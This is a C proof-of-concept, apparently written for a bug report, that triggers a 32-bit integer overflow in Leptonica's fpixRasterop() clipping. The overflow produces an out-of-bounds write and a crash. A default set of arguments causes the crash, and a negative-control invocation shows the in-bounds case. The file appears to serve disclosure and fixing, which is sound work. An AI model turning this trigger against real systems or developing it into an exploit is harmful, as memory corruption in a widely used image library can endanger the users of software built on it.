/*
 * Minimal PoC: Leptonica fpixRasterop() int32 overflow in clipping -> OOB write.
 * The public API documents "Clipping of both src and dest fpix are done
 * automatically"; dx + dw is nevertheless added in l_int32 before clipping.
 *
 * Usage:
 *   ./poc            # dx = 0x40000000, dw = 0x7fffffff  -> OOB write, SEGV
 *   ./poc 0 1        # negative control: in-bounds 1x1 copy -> rc 0
 */
#include <stdio.h>
#include <stdlib.h>
#include "allheaders.h"

int main(int argc, char **argv)
{
    l_int32 dx = (argc > 1) ? (l_int32)strtol(argv[1], NULL, 0) : 0x40000000;
    l_int32 dw = (argc > 2) ? (l_int32)strtol(argv[2], NULL, 0) : 0x7fffffff;
    FPIX *f = fpixCreate(1, 1);
    if (!f) return 2;
    fprintf(stderr, "fpixRasterop(f, %d, 0, %d, 1, f, 0, 0)\n", dx, dw);
    fpixRasterop(f, dx, 0, dw, 1, f, 0, 0);
    fpixDestroy(&f);
    fprintf(stderr, "no crash\n");
    return 0;
}
